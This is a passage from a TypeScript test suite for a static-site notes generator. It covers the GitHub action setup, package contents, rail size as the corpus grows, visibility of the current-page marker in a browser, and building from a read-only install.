  // user-derived value is the Node version, which names nobody. Asserted rather
  // than assumed, so a later edit that adds a path to that message is red.
  const version = runBodies().find((body) => body.includes('engines.node'));
  assert.ok(version, 'the action does not check the Node version');
  assert.doesNotMatch(
    version,
    /console\.error\([^)]*(?:GITHUB_WORKSPACE|process\.cwd|__dirname|GITHUB_ACTION_PATH)/,
    'the version check prints a host path',
  );
});

test('the action resolves the generator from its own checkout', () => {
  // The property that makes this work: `$GITHUB_ACTION_PATH` is where the runner
  // checks out the action's own repository, which *is* the generator. A hardcoded
  // relative path would resolve against the user's workspace instead and find
  // nothing.
  const build = runBodies().find((body) => body.includes('build --content'));
  assert.ok(build, 'no step runs the build');
  assert.match(
    build,
    /\$GITHUB_ACTION_PATH/,
    'the binary is not resolved from the action path, so it would be looked for in the user\'s repository',
  );

  // And the entry point it resolves to exists. The action reads it from
  // `package.json`'s `bin` rather than naming a file, so the gate follows the
  // same route — a `bin` key pointing at a file that does not exist is a red run
  // in a stranger's CI and would otherwise be a green suite here.
  const manifest = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')) as {
    bin: Record<string, string>;
  };
  const entry = Object.values(manifest.bin)[0];
  assert.ok(entry, 'package.json declares no bin, so the action has nothing to resolve');
  assert.ok(
    existsSync(join(ROOT, entry)),
    `package.json's bin names ${entry} and no such file exists in this repository`,
  );
  assert.match(build, /package\.json/, 'the build step does not read the entry point from the manifest');
});

test('the action names the package nowhere, so a rename is one edit', () => {
  // A rename must not be a search. This file needs the package name nowhere: the
  // binary is reached as a path inside the action's own checkout, and
  // `package.json`'s `bin` key is the single place a filename and a package
  // identifier are tied together.
  //
  // Read from the manifest rather than written here, so this gate keeps working
  // through the rename instead of pinning the name it exists to remove.
  const manifest = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')) as { name: string };
  assert.ok(manifest.name.length > 0, 'package.json declares no name, so this gate is vacuous');

  assert.ok(
    !ACTION.includes(manifest.name),
    `action.yml carries the package name (${manifest.name}); a rename would have to find it here too`,
  );

  // The basename is the half that identifies *this project*; the scope only says
  // who publishes it. The package is `@wxxb789/anc`, so the token is `anc` — the
  // name a stranger's repository must not acquire. The old scoped name,
  // `@thoughtscape/publish`, has a generic basename, which is why the rule is
  // "the package's own name" rather than "whatever follows the slash": `anc`
  // distinguishes an identifier, `publish` does not.
  const own = manifest.name.replace(/^@[^/]+\//, '')!;
  assert.ok(
    !new RegExp(own, 'i').test(ACTION),
    `action.yml carries this project's name (${own}); the rename must be one edit, not a search`,
  );

  // Non-vacuity: the scan must be able to find the name at all.
  assert.match(`a line mentioning ${own}`, new RegExp(own, 'i'), 'the scan cannot see the name it looks for');
});

test('nothing init writes into a user\'s repository names this project', () => {
  // The standing constraint: this tool is nobody's in particular. A stranger's
  // `.gitignore` and configuration file are files they will read, edit, and
  // commit, and a project's name in either is residue they did not ask for —
  // and a name that changes later leaves residue naming something that no longer
  // exists.
  //
  // The subject is what reaches *their disk*, which is the seeded header and the
  // config template. Doc comments in this repository's own sources are not that.
  const manifest = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')) as { name: string };
  const own = manifest.name.replace(/^@[^/]+\//, '')!;

  for (const [what, text] of [
    ['the .gitignore header', SEEDED_HEADER],
    ['the config template', CONFIG_TEMPLATE],
  ] as const) {
    assert.ok(!text.includes(manifest.name), `${what} carries the package name`);
    assert.ok(
      !new RegExp(own, 'i').test(text),
      `${what} carries this project's name, which a stranger's repository must not acquire`,
    );
  }

  // Non-vacuity: the scan has to be capable of finding the name. Without this a
  // typo in the pattern reads as a clean result — `docs/gate-reading.md` case 4.
  assert.match(
    `a line mentioning ${own} here`,
    new RegExp(own, 'i'),
    'the scan cannot find the name even when it is present, so its zero means nothing',
  );
});
test('action.yml is in no tarball this package produces', () => {
  // `action.yml` is consumed by `uses:` from a git ref and is meaningless inside
  // `node_modules`. `package.json`'s `files` is a **glob allowlist**, which is
  // what makes the obvious check wrong: an earlier version compared each entry
  // against the literal string `action.yml` with `startsWith`, and a reviewer
  // showed it passes for `"*.yml"`, `"action*"`, and every other glob that would
  // actually pack the file. A prefix test cannot answer a glob question.
  //
  // So the packer is run and the staged tree is inspected — the same instrument
  // `tests/packaging.test.ts` uses, for the same reason: what ships is a fact
  // about the output, not about the manifest. `docs/gate-reading.md` case 5.
  //
  // **What this measures and what it does not.** `compilePackage` stages each
  // `files` entry as a literal path — `existsSync` then `cpSync` — so a *glob*
  // added to the manifest stages nothing here, measured: with `"*.yml"` in
  // `files` this gate stays green while `npm pack`, which does expand globs,
  // would carry the file. The gate is over the artifact this repository's own
  // release step produces, which is the one a consumer installs; a manifest glob
  // is a divergence between two packers and belongs to whoever changes `files`
  // to use one. Verified against the literal spelling, which is the shape a
  // person tidying the manifest actually writes: it turns this red.
  const staged = mkdtempSync(join(tmpdir(), 'tk32-pack-'));
  try {
    compilePackage(staged);
    const packed = filesUnder(staged).map((file) => file.slice(staged.length + 1).replaceAll('\\', '/'));
    assert.ok(packed.length > 0, 'the packer staged nothing, so this scan looked at no files');
    assert.ok(
      packed.includes('package.json'),
      'the staged tree has no package.json, so it is not the artifact this gate means to inspect',
    );
    assert.deepEqual(
      packed.filter((file) => file.endsWith('action.yml')),
      [],
      'action.yml is packed into the tarball, where `uses:` cannot reach it and it does nothing',
    );
  } finally {
    rmSync(staged, { recursive: true, force: true });
  }
});

/* --------------------------------------------------------------- scale -- */

/**
 * The rail's per-page cost is bounded per collection rather than per corpus note.
 *
 * **The defect this closes was quadratic and it landed on the user's bill.** The
 * explorer renders on every page and listed every published note, so a site paid
 * n entries × n pages. Measured through this binary before the bound: 100 notes
 * gave a 7,817 B rail on a 17,245 B page, and 300 gave 23,126 B on 32,566 B —
 * 71% of what a reader downloaded was a list of the pages they had not asked
 * for. At 77 B/entry that is 732 KB per page across 10,000 pages.
 *
 * **Built rather than modelled, and built by the shipped binary.** The rail is
 * markup, so the claim is about output — `docs/gate-reading.md` case 5. It is
 * also the CLI's own corpus shape that matters. Root-level notes form the
 * uncollected group, and a bound applied only to collection facets would leave
 * that ordinary corpus unbounded while every collection fixture stayed green.
 *
 * **Two sizes, because one measures a constant and two measure growth.** A fix
 * that improved the constant and kept the slope would pass any single-size
 * check. The sizes are 60 and 400 — far enough apart that a per-page cost still
 * proportional to the corpus cannot hide in the noise, and small enough that two
 * full builds stay inside one test; `scripts/generate-corpus.ts` produces both
 * from one seed.
 *
 * **Sequential with the rendered gate below, and that is a measurement rather
 * than tidiness.** Each of the two runs a whole Astro build, and run
 * concurrently they took enough CPU to push `tests/math-and-diagrams.test.ts`
 * past the `testTimeout` as it then stood — 30 s; `vitest.config.ts:58` carries
 * the current 90 s — on a file that then finished in 17 s alone, and to redden
 * `tests/backlink-surfaces.test.ts`, which builds its own fixture. Both
 * were flakes in neighbours rather than defects in either file, and both
 * disappeared under `--no-file-parallelism`. `concurrent: false` buys the same
 * result for these two without slackening the global timeout, which would
 * loosen every gate in the repository to settle one. Spelled as the option
 * rather than as `describe.sequential`, which Vitest 4 deprecates in favour of
 * exactly this — `astro check` reports the chained form as `ts(6385)`.
 */
describe('rail scale', { concurrent: false }, () => {
test('the explorer bounds every collection independently of corpus size', () => {
  /** The rail's own bytes and links on one built page. */
  const railOf = (html: string): { bytes: number; links: number; counts: number[] } | undefined => {
    const start = html.indexOf('<nav class="explorer"');
    if (start < 0) return undefined;
    const end = html.indexOf('</nav>', start);
    const rail = html.slice(start, end + '</nav>'.length);
    return {
      bytes: Buffer.byteLength(rail, 'utf8'),
      links: (rail.match(/<li><a href="\/notes\//g) ?? []).length,
      // The number beside each group's label, which must be the collection's
      // size and not the window's.
      counts: [...rail.matchAll(/<span class="explorer-count">(\d+)<\/span>/g)].map(([, n]) => Number(n)),
    };
  };

  /** Build `notes` synthetic notes through the binary and measure one note page. */
  const measure = (
    notes: number,
  ): {
    bytes: number;
    links: number;
    counts: number[];
    pages: number;
    cards: number;
    listingPages: number;
    largest: number;
    second: string;
    sitemap: string;
  } =>
    scratch(`tk36-scale-${notes}-`, (root) => {
      const corpus = join(root, 'notes');
      mkdirSync(corpus, { recursive: true });
      // Awaited through a subprocess rather than by making this test async:
      // `generateCorpus` is async and this file's `scratch` helper is not.
      // `pathToFileURL` rather than a separator replacement — an import
      // specifier on win32 is a URL, and `Q:\repos\…` is not one.
      const generate = spawnSync(
        process.execPath,
        [
          '--input-type=module',
          '-e',
          `import { generateCorpus } from ${JSON.stringify(pathToFileURL(join(ROOT, 'scripts/generate-corpus.ts')).href)};` +
            `await generateCorpus(${JSON.stringify(corpus)}, { notes: ${notes}, seed: 7 });`,
        ],
        { encoding: 'utf8' },
      );
      assert.equal(generate.status, 0, `corpus generation failed:\n${generate.stdout}${generate.stderr}`);

      const build = cli(root, 'build', '--content', 'notes', '--out', 'dist');
      assert.equal(build.status, 0, `the ${notes}-note build failed:\n${build.output}`);

      const noteDirectory = join(root, 'dist', 'notes');
      const slugs = readdirSync(noteDirectory);
      // A note page rather than the home page: the home page opens no group, so
      // its rail is closed disclosures and would measure the wrong thing.
      const rail = railOf(readFileSync(join(noteDirectory, slugs[0]!, 'index.html'), 'utf8'));
      assert.ok(rail, `the ${notes}-note build renders no rail at all, so nothing was measured`);
      // The home page and every continuation it links are the only surfaces
      // listing every note once the rail is windowed, so this is the last link
      // of the reachability argument — and it was the ungated one. The crawl
      // follows the rendered `pager-next` anchor, so a listing that paginated
      // but did not link its continuation fails here rather than passing a
      // count computed from the expected page names.
      const visited = new Set<string>();
      let cards = 0;
      let route = '/';
      for (;;) {
        assert.ok(!visited.has(route), `the home listing revisits ${route}`);
        visited.add(route);
        const html = readFileSync(join(root, 'dist', route.slice(1), 'index.html'), 'utf8');
        cards += (html.match(/<article class="note-card">/g) ?? []).length;
        const next = /<a class="pager-next" href="([^"]+)"/.exec(html)?.[1];
        if (next === undefined) break;
        route = next;
      }
      // Bounded HTML: the page target the goal states, measured on every file
      // this build emitted rather than on the home page alone.
      let largest = 0;
      const pending = [join(root, 'dist')];
      while (pending.length > 0) {
        const directory = pending.pop()!;
        for (const entry of readdirSync(directory, { withFileTypes: true })) {
          const path = join(directory, entry.name);
          if (entry.isDirectory()) pending.push(path);
          else if (entry.name.endsWith('.html')) largest = Math.max(largest, statSync(path).size);
        }
      }
      const secondPath = join(root, 'dist', 'page', '2', 'index.html');
      const second = existsSync(secondPath) ? readFileSync(secondPath, 'utf8') : '';
      const sitemap = readFileSync(join(root, 'dist', 'sitemap.xml'), 'utf8');
      return { ...rail, pages: slugs.length, cards, listingPages: visited.size, largest, second, sitemap };
    })!;

  const small = measure(60);
  const large = measure(400);

  // Non-vacuity in the only direction that matters: the corpora really do differ
  // in size, so an equal rail is a bound rather than two runs of one corpus.
  assert.ok(
    large.pages > small.pages * 4,
    `the two builds produced ${small.pages} and ${large.pages} note pages — they are not different corpora`,
  );

  // Each group contributes at most one window. The number of first-folder
  // collections may grow, but adding notes to an existing group cannot make its
  // rail slice grow past the declared bound.
  for (const [name, built] of [
    ['small', small],
    ['large', large],
  ] as const) {
    const expectedLinks = built.counts.reduce((sum, count) => sum + Math.min(count, GROUP_WINDOW), 0);
    assert.equal(
      built.links,
      expectedLinks,
      `${name} rail draws ${built.links} note links for groups ${JSON.stringify(built.counts)}; ` +
        `the per-group bound predicts ${expectedLinks}`,
    );
    assert.equal(
      built.counts.reduce((sum, count) => sum + count, 0),
      built.pages,
      `${name} rail group counts do not partition the ${built.pages} published notes`,
    );
  }
  assert.ok(
    large.bytes < small.bytes * 1.5,
    `the rail is ${small.bytes} B on the small corpus and ${large.bytes} B on the large one — ` +
      'bounded groups still leave bytes growing with notes',
  );
  assert.ok(
    large.counts.some((count) => count > GROUP_WINDOW),
    'no large-corpus group exceeds the window, so the bound was not exercised',
  );

  // **Nothing became unreachable.** Collection windows expand through their
  // collection indexes; the uncollected window expands through the home page's
  // paginated listing, which is crawled through its own anchors. Checked at both
  // sizes because a grid that silently paginated past some threshold would
  // satisfy the small one alone.
  for (const [name, built] of [
    ['small', small],
    ['large', large],
  ] as const) {
    assert.equal(
      built.cards,
      built.pages,
      `${name}: the home listing links ${built.cards} of ${built.pages} published notes — the rail ` +
        'is windowed, so a listing that does not reach the whole corpus makes the missing notes unreachable',
    );
    assert.ok(
      built.largest <= 250 * 1024,
      `${name}: the largest generated HTML document is ${built.largest} B, over the 250 KB bound`,
    );
  }
  assert.ok(
    large.listingPages > small.listingPages,
    `the ${small.pages}-note build used ${small.listingPages} listing pages and the ${large.pages}-note ` +
      `one ${large.listingPages} — the listing did not paginate with the corpus`,
  );
  // The head links the adjacent pages, and page two is its own canonical page
  // rather than a duplicate of page one.
  assert.match(
    large.second,
    /<link rel="canonical" href="[^"]*\/page\/2\/"/,
    'page two does not declare itself canonical',
  );
  assert.match(
    large.second,
    /<link rel="prev" href="[^"]*\/"/,
    'page two does not link its previous page in the document head',
  );
  assert.match(
    large.second,
    /<a class="pager-next" href="\/page\/3\/"/,
    'page two does not link its next page with a static anchor',
  );
  // The sitemap names exactly the listing pages the build emitted. The 400-note
  // corpus is the only gate corpus large enough to paginate, so this is where
  // the sitemap's continuation set is checked against a real build.
  const listingPages = pageCount(large.pages);
  assert.ok(listingPages > 1, 'the 400-note corpus did not paginate, so the sitemap was not exercised');
  for (const route of [
    '/page/2/',
    `/page/${listingPages}/`,
    '/recent/page/2/',
    `/recent/page/${listingPages}/`,
  ]) {
    // The origin is the build's own; matching the path inside `<loc>` keeps this
    // gate out of the "no source file hardcodes the configured origin" rule.
    assert.ok(large.sitemap.includes(`${route}</loc>`), `the sitemap omits ${route}`);
  }
  assert.ok(
    !large.sitemap.includes(`/page/${listingPages + 1}/`),
    'the sitemap lists a page that does not exist',
  );
}, 600_000);

/**
 * The reader's own position in the rail is on screen without scrolling the rail.
 *
 * **This is what made the bound a correctness fix rather than only a bytes fix,
 * and it is measured in a browser because no other instrument can see it.** The
 * rail's whole contextual claim is `aria-current="page"` — three non-colour
 * signals in `global.css` and an announcement to a screen reader. But the rail
 * is `max-height: calc(100vh - 7rem)` with `overflow-y: auto`, so past its own
 * row budget that marker renders *below the fold of its own scroll container*:
 * present in the markup, invisible to the reader, and every string gate in this
 * repository green about it.
 *
 * Measured through the shipped binary before the bound, at 1280×720 over 40 note
 * pages: at 100 notes 31 of 40 put the marker outside the visible box, and at
 * 300 notes 40 of 40 did. A reader on a 300-note site was shown a wall of titles
 * that never contained the one they were reading.
 *
 * 1280×720 because it is the smallest viewport at which the rail is a column at
 * all — the two-column layout switches on at 64rem — and so the one with the
 * fewest visible rows. A gate at 1440×900 would have 21 rows to play with and
 * would pass a window this one refuses.
 *
 * **This is the only instrument that constrains `GROUP_WINDOW`'s value.** Every
 * other gate over the window asserts its *shape* — centred, bounded, `total`
 * distinct from the drawn slice — and is deliberately written in terms of the
 * constant, so all of them stay green at any value. Measured: with the window at
 * 40, `tests/collection-navigation.test.ts` is 20 of 20 green and only this test
 * goes red. Anyone deleting or weakening it is removing the whole basis for the
 * number, which is why it must report "could not look" as a skip rather than as
 * a pass — `docs/gate-reading.md` case 3.
 */
test('the rail shows the reader their own position without scrolling', async (context) => {
  const { chromium } = await import('playwright');
  let executable: string | undefined;
  try {
    executable = chromium.executablePath();
  } catch {
    executable = undefined;
  }
  if (executable === undefined || !existsSync(executable)) {
    // `context.skip` with the reason, not a bare `return` — which Vitest records
    // as **passed**, so a host with no browser would report the one gate behind
    // this bound as green having measured nothing. That is exactly the shape
    // `docs/gate-reading.md` case 3 names: "could not look" must not be spelled
    // like "looked and found nothing". `tests/rendered-page.test.ts` reaches the
    // same place through its own `requireBrowser`.
    return context.skip('run `pnpm exec playwright install chromium` for the rendered rail gate');
  }

  const directory = mkdtempSync(join(tmpdir(), 'tk36-rendered-'));
  const server = createServer((request, response) => {
    let path = join(directory, 'dist', decodeURIComponent((request.url ?? '/').split('?')[0]!));
    if (existsSync(path) && statSync(path).isDirectory()) path = join(path, 'index.html');
    if (!existsSync(path)) {
      response.writeHead(404);
      response.end();
      return;
    }
    response.writeHead(200, {
      'content-type': path.endsWith('.css') ? 'text/css; charset=utf-8' : 'text/html; charset=utf-8',
    });
    response.end(readFileSync(path));
  });

  try {
    const corpus = join(directory, 'notes');
    mkdirSync(corpus, { recursive: true });
    const generate = spawnSync(
      process.execPath,
      [
        '--input-type=module',
        '-e',
        `import { generateCorpus } from ${JSON.stringify(pathToFileURL(join(ROOT, 'scripts/generate-corpus.ts')).href)};` +
          `await generateCorpus(${JSON.stringify(corpus)}, { notes: 300, seed: 7 });`,
      ],
      { encoding: 'utf8' },
    );
    assert.equal(generate.status, 0, `corpus generation failed:\n${generate.stdout}${generate.stderr}`);

    const build = cli(directory, 'build', '--content', 'notes', '--out', 'dist');
    assert.equal(build.status, 0, `the build failed:\n${build.output}`);

    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const origin = `http://127.0.0.1:${(server.address() as { port: number }).port}`;

    const browser = await chromium.launch();
    try {
      const page = await browser.newPage({ viewport: { width: 1280, height: 720 }, javaScriptEnabled: false });
      const slugs = readdirSync(join(directory, 'dist', 'notes')).sort();
      // A sample rather than all 285: each navigation is a real page load, and
      // 40 spread across the corpus is enough to have caught the defect at every
      // size it was measured at — it was 40 of 40 failing before the bound.
      const step = Math.max(1, Math.floor(slugs.length / 40));
      const tailRegression = 'notes-reference-marsh-cloud-129';
      assert.ok(slugs.includes(tailRegression), 'the wrapped-title tail regression is absent');
      const sampled = [...new Set([
        ...slugs.filter((_, index) => index % step === 0).slice(0, 40),
        tailRegression,
      ])];

      const hidden: string[] = [];
      let checked = 0;
      for (const slug of sampled) {
        await page.goto(`${origin}/notes/${slug}/`, { waitUntil: 'load' });
        const state = await page.evaluate(() => {
          const rail = document.querySelector('.explorer');
          if (rail === null) return 'no-rail';
          const current = rail.querySelector('[aria-current="page"]');
          if (current === null) return 'no-marker';
          const railBox = rail.getBoundingClientRect();
          const markerBox = current.getBoundingClientRect();
          // Inside the rail's own visible box, at the scroll position the reader
          // arrives at. Not `isIntersecting` against the viewport, which would
          // be green for a marker the rail has scrolled out of view.
          return markerBox.top >= railBox.top && markerBox.bottom <= railBox.bottom
            ? 'visible'
            : 'below-the-fold';
        });
        assert.notEqual(state, 'no-rail', `${slug}: renders no rail, so nothing was measured`);
        assert.notEqual(state, 'no-marker', `${slug}: the rail does not mark the note being read`);
        checked += 1;
        if (state !== 'visible') hidden.push(slug);
      }

      // Non-vacuity: a run that navigated nowhere reports zero hidden markers
      // exactly like a run where every marker was visible.
      assert.ok(checked >= 30, `only ${checked} pages were measured, so a clean result proves little`);
      assert.deepEqual(
        hidden,
        [],
        `${hidden.length} of ${checked} pages render aria-current="page" outside the rail's visible ` +
          'box — the reader is shown a list of notes that does not contain the one they are reading',
      );
    } finally {
      await browser.close();
    }
  } finally {
    server.close();
    rmSync(directory, { recursive: true, force: true });
  }
}, 600_000);
});

/**
 * A dependency installed read-only still builds.
 *
 * `node_modules` is commonly mounted or chmodded read-only in CI images and in
 * some package managers' stores, and the build used to create its private
 * workspace with `mkdtemp(PACKAGE_ROOT/.anc-build-)` — so that install could not
 * build at all. The fallback keeps every private intermediate outside the
 * package: a copy of the project surface is Astro's root, and the package's
 * ancestor `node_modules` chain is linked beside it.
 *
 * The package is copied so the repository's own directory is never chmodded. A
 * POSIX directory mode refuses the write directly; Windows does not treat the
 * read-only bit as a write barrier for directories, so an explicit deny ACE is
 * applied there. Either way a probe proves the write is refused before the
 * build runs, and a platform that still permits it skips with that reason rather
 * than passing: `docs/gate-reading.md` case 3.
 */
test('a read-only package root builds through a temporary workspace', (context) => {
  const root = mkdtempSync(join(tmpdir(), 'anc-readonly-root-'));
  const pkg = join(root, 'package');
  const user = join(root, 'notes-repo');
  let restore = () => {};
  try {
    mkdirSync(pkg, { recursive: true });
    for (const name of ['bin', 'scripts', 'src', 'public', 'astro.config.mjs', 'package.json', 'tsconfig.json']) {
      cpSync(join(ROOT, name), join(pkg, name), { recursive: true });
    }
    symlinkSync(join(ROOT, 'node_modules'), join(pkg, 'node_modules'), process.platform === 'win32' ? 'junction' : 'dir');
    mkdirSync(join(user, 'notes'), { recursive: true });
    writeFileSync(join(user, 'notes', 'note.md'), '# Note\n\nThe body.\n', 'utf8');

    restore = process.platform === 'win32' ? denyWrites(pkg) : (chmodSync(pkg, 0o555), () => chmodSync(pkg, 0o755));
    let enforced = false;
    try {
      const probe = mkdtempSync(join(pkg, '.probe-'));
      rmSync(probe, { recursive: true, force: true });
    } catch {
      enforced = true;
    }
    if (!enforced) return context.skip('this platform does not refuse a directory write');

    const result = spawnSync(
      process.execPath,
      [join(pkg, 'bin', 'anc.mjs'), 'build', '--content', 'notes', '--out', 'dist'],
      { cwd: user, encoding: 'utf8', timeout: 300_000 },
    );
    assert.equal(result.status, 0, `the read-only package build failed:\n${result.stdout}${result.stderr}`);
    assert.ok(existsSync(join(user, 'dist', 'index.html')), 'the build produced no home page');
    assert.ok(existsSync(join(user, 'dist', 'notes', 'note', 'index.html')), 'the build produced no note page');
    // The deny entry also blocks listing the directory, so restore first and
    // then inspect what the build left behind.
    restore();
    const created = readdirSync(pkg).filter((name) => name.startsWith('.'));
    assert.deepEqual(
      created,
      [],
      `the build wrote inside the read-only package root: ${created.join(', ')}`,
    );
  } finally {
    restore();
    try {
      chmodSync(pkg, 0o755);
    } catch {
      // The package directory may not exist if the copy failed early.
    }
    rmSync(root, { recursive: true, force: true, maxRetries: 3, retryDelay: 100 });
  }
}, 300_000);

/** Deny this user write access to a directory on Windows, returning the undo. */
function denyWrites(directory: string): () => void {
  const user = process.env.USERNAME ?? '';
  // Non-inherited: the directory refuses new entries, while the files inside it
  // (which the build only reads) keep their own access.
  const applied = spawnSync('icacls', [directory, '/deny', `${user}:(W)`], { encoding: 'utf8' });
  assert.equal(applied.status, 0, `could not deny writes on ${directory}: ${applied.stdout}${applied.stderr}`);
  return () => {
    spawnSync('icacls', [directory, '/remove:d', user], { encoding: 'utf8' });
  };
}
